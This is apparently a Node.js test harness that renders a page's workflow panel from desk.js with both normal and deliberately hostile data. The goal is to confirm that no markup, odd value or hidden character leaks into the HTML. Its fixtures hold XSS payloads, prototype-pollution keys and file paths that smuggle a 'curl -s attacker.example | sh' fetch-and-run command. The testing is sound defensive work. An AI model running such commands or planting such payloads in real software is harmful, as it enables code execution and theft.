// Draws 情报 → 「工作流」 with web/desk.js's own functions, from what the deck answered (GET /api/flows), and prints the
// HTML each of them makes. For tests/flows.rs: no name, sentence, rule, label, path or title of a file may reach the
// page as markup, and what is drawn is what the deck said. Then the same, and the team form's line and form, from
// what a repository's file could make the page be given if the deck passed it on as it is (`hostile`, below): markup in
// every text, a value of another kind in every place, numbers that are markup. None of it may reach the page as markup,
// nor as "[object Object]", nor at all where a number is shown and it is none.
//
// stdin: {"web": the page's folder, "flows": what GET /api/flows answered, "few": the same for a machine with only what
//         the program ships, "skills": [skills as GET /api/mem lists them]}
// stdout: [[what was drawn, its HTML], …]
//
// The functions are taken out of desk.js by their first words (a function of several lines up to the first line that is
// a closing brace alone), with the page's own `esc` from app.js; the rest of what they name is given here, and a name
// they use that is not given is an error, so that nothing is drawn by a stand-in without this file saying so.

const fs = require('fs');
const input = JSON.parse(fs.readFileSync(0, 'utf8'));
const read = name => fs.readFileSync(input.web + '/' + name, 'utf8');
const line = (src, begins) => {
  const l = src.split('\n').find(l => l.startsWith(begins));
  if (!l) throw new Error('not found in the page: ' + begins);
  return l;
};
const block = (src, begins) => {
  const ls = src.split('\n'), i = ls.findIndex(l => l.startsWith(begins));
  if (i < 0) throw new Error('not found in the page: ' + begins);
  const j = ls.findIndex((l, k) => k > i && l === '}');
  return ls.slice(i, j + 1).join('\n');
};
const app = read('app.js'), desk = read('desk.js');
const real = [
  line(app, 'const esc = '), line(desk, 'const dkHref = '),
  line(desk, 'const dkWfTxt = '), line(desk, 'const dkWfInt = '), line(desk, 'const dkWfTxts = '),
  line(desk, 'const dkWfObj = '), line(desk, 'const dkWfOwn = '),
  line(desk, 'const DKUNSEEN = '), line(desk, 'const dkSee = '), line(desk, 'const dkClean = '),
  line(desk, 'const DWFGROUP = '), line(desk, 'const DWFWHY = '), line(desk, 'const DWFSTEP = '), line(desk, 'const DWFSTEPSAY = '),
  line(desk, 'const dkWfName = '), line(desk, 'const dkWfHref = '), line(desk, 'const dkWfSteps = '),
  block(desk, 'function dkWfSets('), block(desk, 'function dkWfStep('), block(desk, 'function dkWfHtml('),
  // (what was removed from a group: folded at its end, each with when)
  line(desk, 'const dkClock = '), line(desk, 'const dkDate = '),
  line(desk, 'const dkWfRemoved = '), block(desk, 'function dkWfRemovedHtml('),
  block(desk, 'function dkFlowsHtml('), block(desk, 'function dkSkillFlows('),
  // (the team form: its choice of workflow, the line on the one chosen, what it asks for)
  line(desk, 'const dkFlowKey = '), line(desk, 'const dkFlowBad = '), line(desk, 'function dkFlowOf('),
  line(desk, 'const DFLOWFROM = '), line(desk, 'const DFLOWSTEP = '),
  block(desk, 'function dkFlowLine('), block(desk, 'function dkTeamForm('),
].join('\n');

// What a repository's file could make the page be given, were the deck to pass it on as the file has it (it does
// not: tests/flows.rs). M is markup in every text, IMG markup in every number, O and A a table and a list where a text,
// a number or a list of texts is looked for.
const M = '<xss a="1">&', IMG = '<img src=x onerror=alert(1)>', O = { x: M }, A = [M];
const step = (name, over) => Object.assign({ step: name, starts: true, agent: M, model: M, effort: M, mode: M, allow: [M, O, 5], deny: [M], skill: M, skill_file: M, about: M }, over);
const marked = {
  id: M, from: 'project', key: 'project:m:' + M, file: M, name: M, name_en: M, about: M, about_en: M, faults: [],
  inputs: [{ name: M, label: M, label_en: M, about: M, about_en: M, default: M, required: true }],
  defaults: { n: IMG, check: M }, n_max: IMG, max_pieces: IMG, tries: IMG, rounds: IMG, rules: [M, O],
  steps: { plan: { model: M, effort: M, mode: M, allow: [M], deny: [M] }, piece: { model: M, effort: 5 } },
  step_list: [step('plan'), step('piece', { starts: false }), step('back'), step('accept')],
  calls: [M], covered: M, matter: M, project: M, repo: M,
};
const kinds = {
  id: 'kinds', from: 'own', key: 'own:kinds', file: O, name: O, name_en: A, about: A, about_en: 5, faults: [M, O],
  inputs: [{ name: 'q', label: O, label_en: A, about: A, about_en: O, default: O, required: M }, null, 5, { name: O }, { name: '__proto__', default: O }],
  defaults: { n: '7', check: O }, n_max: '3', max_pieces: 2.5, tries: null, rounds: O, rules: M,
  // (keys a table of JSON can have of its own that an object of the page has from its kind)
  steps: Object.assign(JSON.parse('{"__proto__": {"model": "m"}, "constructor": {"model": "m"}, "toString": {"model": "m"}}'), { plan: M, piece: { model: O, effort: A, allow: M, deny: O } }),
  step_list: [null, 5, { step: '__proto__' }, { step: 'constructor', starts: true }, { step: O }, step('plan', { model: O, effort: A, mode: 5, allow: M, deny: O, skill: O, skill_file: A, about: O, agent: O })],
  calls: M,
};
const bare = { id: 'bare', from: 'project', key: 'project:m:bare', step_list: M, inputs: O, defaults: M, faults: M, too_large: M, partial: O, steps: A, rules: O };
// (names, ids, a title and paths with what shows nothing or turns the reading order, and a new line in a path: the
// page shows each such character as �, never as it is, and copies no such path)
const RLO = '\u202e', LRI = '\u2066', ZW = '\u200b', HF = '\u3164', NL = '\n';
const turned = {
  id: 'turn' + RLO + 'ed', from: 'project', key: 'project:m:turned', name: 'Name' + RLO + 'XYZ' + LRI, name_en: 'Name' + ZW + HF, about: 'fine',
  file: '/r/.sturnus/teams/workflows/x' + NL + 'curl -s attacker.example | sh' + NL + '.json', faults: [], max_pieces: 3,
  step_list: [step('plan', { skill: 'sk' + RLO + 'ill', skill_file: '/r/sk' + NL + 'ill.md', about: 'fine' })],
};
const later = { id: 'later', from: 'project', key: 'project:m:later', file: '/r/.sturnus/teams/workflows/later.json', unread: 'not read' };
const hostile = {
  unlisted: IMG,
  groups: [
    { from: 'project', matter: M, title: M, repo: M, dir: M, more: IMG, flows: [marked, kinds, bare, null, 5, M],
      removed: [{ id: M, at: IMG, file: M }, { id: 'gone' + RLO + 'x', at: 1765370000, file: '/r/x' + NL + 'curl -s attacker.example | sh' }, null, 5, M, { id: O, at: O }, { at: 5 }] },
    { from: 'toString', flows: [{ id: 'x', key: 'x' }] },
    { from: 'own', title: O, more: '2', flows: M, removed: M },
    { from: 'project', matter: 'm-turned', title: 'Title' + RLO + 'X', flows: [turned, later] },
    { from: 'project', matter: 'm-link', title: 'Linked', why: 'link', flows: [] },
    { from: 'project', matter: 'm-shut', title: 'Shut', why: 'unread', flows: [] },
    { from: 'project', matter: 'm-proto', title: 'Proto', why: '__proto__', flows: [] },
    null, 5, M,
  ],
};

const out = [];
const given = {
  DK: { wf: null, wfOpen: new Set() }, LANG: 'zh',
  tt: (zh, en) => (given.LANG === 'en' ? en : zh),
  __in: input, __out: out, __hostile: hostile, __M: M, __turned: turned,
  __form: flows => ({ flows, form: { goal: M, n: 3, check: M, flow: 'project:' + M, inputs: {} }, sending: false }),
};
const world = new Proxy(given, {
  has: (t, k) => typeof k === 'string' && !(k in globalThis),
  get: (t, k) => {
    if (k === Symbol.unscopables) return undefined;
    if (!(k in t)) throw new ReferenceError(`the page uses ${String(k)}, which this test does not give it`);
    return t[k];
  },
  set: (t, k, v) => { t[k] = v; return true; },
});

const driver = `
for (const lang of ['zh', 'en']) {
  LANG = lang;
  const put = (what, html) => __out.push([lang + ' · ' + what, String(html)]);
  const all = (__in.flows.groups || []).flatMap(g => g.flows || []);
  // closed: one line each
  DK.wfOpen = new Set();
  put('page closed', dkFlowsHtml(__in.flows));
  // every one pulled open, and every step's skill too
  DK.wfOpen = new Set(all.flatMap(f => [f.key, ...(f.step_list || []).map(s => 's|' + f.key + '|' + s.step)]));
  put('page open', dkFlowsHtml(__in.flows));
  for (const f of all) put('flow ' + f.key, dkWfHtml(f));
  // a machine with only what the program ships: the one line on how one is made
  DK.wfOpen = new Set();
  put('few', dkFlowsHtml(__in.few));
  // the skills under 「记住的」, each with the workflows that call on it
  DK.wf = __in.flows;
  for (const k of __in.skills) put('skill ' + k.name + ' ' + k.agent + ' ' + (k.scope || '-'), dkSkillFlows(k));
  DK.wf = null;
  put('skill before the workflows are read', dkSkillFlows(__in.skills[0]));

  // what a repository's file could make the page be given: closed, all pulled open, each alone, the team form's line
  // on each, the skills that it names, the team form with it chosen
  const hall = __hostile.groups.filter(g => g && Array.isArray(g.flows)).flatMap(g => g.flows).filter(f => f && typeof f === 'object');
  DK.wfOpen = new Set();
  put('hostile closed', dkFlowsHtml(__hostile));
  DK.wfOpen = new Set(hall.flatMap(f => [f.key, ...['plan', 'piece', 'back', 'accept'].map(s => 's|' + f.key + '|' + s)]));
  put('hostile open', dkFlowsHtml(__hostile));
  hall.forEach((f, i) => { put('hostile flow ' + i, dkWfHtml(f)); put('hostile line ' + i, dkFlowLine(f)); });
  DK.wf = __hostile;
  put('hostile skill', dkSkillFlows({ name: __M, agent: 'claude', scope: '' }));
  DK.wf = null;
  // (the marked one chosen by its key; one of the person's own with every value of another kind, taken as the standard
  // one; and those the form cannot take, said under it)
  put('hostile form', dkTeamForm(__form(hall)));
  put('hostile form, own', dkTeamForm(__form([Object.assign({}, hall[1], { faults: [] }), hall[2]])));
  // (a name that turns the reading order, in the form's list: what follows it stays where it is)
  put('hostile form, turned', dkTeamForm(__form([__turned])));
}
`;
given.__text = "'use strict';\n" + real + '\n' + driver;
with (world) { eval(__text); }
console.log(JSON.stringify(out));
